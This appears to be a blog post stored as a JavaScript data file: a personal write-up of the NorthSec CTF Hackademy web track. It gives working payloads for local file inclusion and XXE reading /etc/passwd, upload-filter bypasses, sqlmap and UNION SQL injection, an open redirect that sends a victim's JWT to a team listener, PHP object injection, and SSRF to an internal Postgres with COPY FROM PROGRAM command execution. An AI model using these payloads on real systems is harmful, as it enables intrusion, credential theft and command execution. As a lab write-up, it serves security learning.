/**
 * Post: NorthSec CTF: Hackademy track notes
 */
window.PL1_POSTS.push({
  slug: "nsec-ctf-hackademy-track-writeup",
  title: "NorthSec CTF: Hackademy track notes",
  subtitle: "A personal refresher covering the classic web security fundamentals that show up every year in the NorthSec Hackademy track.",
  date: "2023-11-03",
  readTime: "9 min read",
  category: ["CTF", "WRITE-UP"],
  mitre: ["T1190"],
  summary: "Personal cheat-sheet and write-up for the NorthSec CTF Hackademy track: recon basics, file inclusion, XXE, upload validation bypasses, SQL injection, open redirect, PHP deserialization, and SSRF.",
  sections: [
    {
      id: "overview-and-recon",
      heading: "01. Automatization 101 & 102 (check the obvious first)",
      blocks: [
        {
          type: "p",
          text: "Every year, in the NorthSec CTF, when I come face to face with the Hackademy track, I just forget the basics. This write-up is intended for my personal use in this same track next year (feel free to use this too)."
        },
        {
          type: "p",
          text: "**Automatization 101:** Check the HTML source code first before reaching for scanners or fuzzers. Developers in introductory challenges almost always leave comments, hidden endpoints, or notes straight in the markup."
        },
        {
          type: "p",
          text: "**Automatization 102:** Check `/robots.txt` right after viewing page source. Disallowed paths often point straight to admin panels, staging routes, or the next flag."
        }
      ]
    },
    {
      id: "file-inclusion-and-xxe",
      heading: "02. Inclusion 101, 102 & 103 (LFI, XXE, and PHP filter wrappers)",
      blocks: [
        {
          type: "p",
          text: "**Inclusion 101 (Local File Inclusion):** When a URL loads pages dynamically via `?page=welcome.php`, test whether it resolves filesystem paths directly by swapping `welcome.php` for `/etc/passwd`."
        },
        {
          type: "p",
          text: "**Inclusion 102 (XXE):** Check the page source to confirm the endpoint accepts XML, intercept the request in Burp Repeater, and declare an external `SYSTEM` entity pointing to `file:///etc/passwd` (thanks lolkatz):"
        },
        {
          type: "code",
          language: "text",
          title: "inclusion_102_xxe.xml",
          code: `<!DOCTYPE foo [ <!ELEMENT foo ANY ><!ENTITY ext SYSTEM "file:///etc/passwd" >]>
<function><getConversation>&ext;</getConversation></function>`
        },
        {
          type: "p",
          text: "**Inclusion 103 (PHP Filter Wrapper):** Trying to include `index.php` normally causes the server to execute it instead of showing its contents. Wrapping the target with PHP's `convert.base64-encode` filter returns the raw PHP source safely as Base64, which you can decode locally to read the hardcoded flag:"
        },
        {
          type: "code",
          language: "bash",
          title: "inclusion_103_php_filter.txt",
          code: `?page=php://filter/convert.base64-encode/resource=index.php`
        }
      ]
    },
    {
      id: "file-upload-bypasses",
      heading: "03. Upload 101 to 104 (how upload filters break)",
      blocks: [
        {
          type: "p",
          text: "The Upload series walks through the four classic validation mistakes web applications make when restricting uploaded files to images:"
        },
        {
          type: "table",
          headers: ["Stage", "Validation Check", "Bypass Used in the CTF"],
          rows: [
            ["**Upload 101**", "Checks only for an image extension anywhere in the name", "Create a tiny PHP file (`<?php echo 'Hello World'; ?>`) named `script.jpg.php`"],
            ["**Upload 102**", "Trusts the client-supplied `Content-Type` header", "Upload the script and modify `Content-Type` to `image/jpeg` in Burp Repeater"],
            ["**Upload 103**", "Inspects leading magic bytes of the file", "Prepend the 8-byte PNG signature (`89 50 4E 47 0D 0A 1A 0A`) before the PHP tag"],
            ["**Upload 104**", "Blocks `.php` via a narrow extension denylist", "Use an alternate PHP-handled extension like `script.png.php3`"]
          ]
        }
      ]
    },
    {
      id: "sql-injection",
      heading: "04. SQL 101 & 102 (automated vs. manual UNION injection)",
      blocks: [
        {
          type: "p",
          text: "**SQL 101:** Kinda hard for a 101 track, but pointing `sqlmap` at the POST login form parameters lets you verify the current database and dump the flag table:"
        },
        {
          type: "code",
          language: "bash",
          title: "sql_101_sqlmap.sh",
          code: `sqlmap -u "URL HERE" --data "password=admin&username=admin" -p "password,username" --method POST --current-db --dump --technique=BEUSTQ`
        },
        {
          type: "p",
          text: "**SQL 102:** Directly in the `username` field, a manual `UNION SELECT` matching the expected column count lets you bypass the query logic cleanly:"
        },
        {
          type: "code",
          language: "text",
          title: "sql_102_union.txt",
          code: `' union SELECT '','',''--`
        }
      ]
    },
    {
      id: "open-redirect",
      heading: "05. Open Redirect 101 (leaking a short-lived JWT)",
      blocks: [
        {
          type: "p",
          text: "On the CTF network, our team owns a small listener server (`http://shell.ctf`). Passing that host to the unvalidated redirect parameter (`URL.ctf/?sub_url=http://shell.ctf`) sends the simulated victim straight to our server and exposes their JWT in the access logs."
        },
        {
          type: "p",
          text: "From there, replay the captured JWT back into `URL.ctf/?identity=<JWT>` to authenticate as that user. Reminder: the captured token expires quickly (20-minute window), so use it right away."
        }
      ]
    },
    {
      id: "php-deserialization",
      heading: "06. Serialize 101 (PHP object injection)",
      blocks: [
        {
          type: "p",
          text: "Inspecting the challenge source code shows a `Hackademy` class that calls a method stored in `private $call` (normally `WelcomeMessage`), alongside a hidden helper method named `GiveMeFlagPrettyPlease()`. Constructing and serializing a `Hackademy` instance with `$call = \"GiveMeFlagPrettyPlease\"`, then Base64-encoding the serialized string for the URL parameter, invokes the flag function when the server calls `unserialize()`:"
        },
        {
          type: "code",
          language: "php",
          title: "serialize_101_payload.php",
          code: `<?php
    class Hackademy {
        private $call = "GiveMeFlagPrettyPlease";
    }
    $serialized = serialize(new Hackademy());
    echo $serialized;
?>`
        }
      ]
    },
    {
      id: "ssrf-and-postgres",
      heading: "07. Forgery 101, 102 & 103 (SSRF from local config to internal Postgres)",
      blocks: [
        {
          type: "p",
          text: "**Forgery 101:** Supplying `file:///var/www/html/api/config.php` in the URL input triggers a Server-Side Request Forgery (`file://` scheme read). That leaks the first flag plus database credentials (`postgres` / `Let&me=in`) for the internal service in Forgery 102."
        },
        {
          type: "p",
          text: "**Forgery 102:** Pivoting the SSRF request to the internal endpoint (`POST http://localhost:8080`) with URL-encoded credentials (`user=postgres&password=Let%26me%3Din`) lets us query `pg_tables` to discover the exact flag table name and read it:"
        },
        {
          type: "code",
          language: "text",
          title: "forgery_102_ssrf_postgres.txt",
          code: `URL: http://localhost:8080
Method: POST

# 1. Enumerate tables
user=postgres&password=Let%26me%3Din&query=SELECT * FROM pg_tables

# 2. Read the discovered flag table
user=postgres&password=Let%26me%3Din&query=SELECT * from flag.flag_<suffix>`
        },
        {
          type: "p",
          text: "**Forgery 103:** Because the database account connects as the `postgres` superuser, PostgreSQL's `COPY ... FROM PROGRAM` feature demonstrates why least-privilege DB roles matter. In the lab, listing `/` and reading the discovered root flag file recovers the final flag:"
        },
        {
          type: "code",
          language: "sql",
          title: "forgery_103_postgres_copy_program.sql",
          code: `DROP TABLE IF EXISTS cmd_exec;
CREATE TABLE cmd_exec(cmd_output text);
COPY cmd_exec FROM PROGRAM 'ls /';
SELECT * FROM cmd_exec;
COPY cmd_exec FROM PROGRAM 'cat /flag_is_in_here_<suffix>.txt';
SELECT * FROM cmd_exec;`
        },
        {
          type: "p",
          text: "Enjoy the free points :-)"
        }
      ]
    }
  ]
});
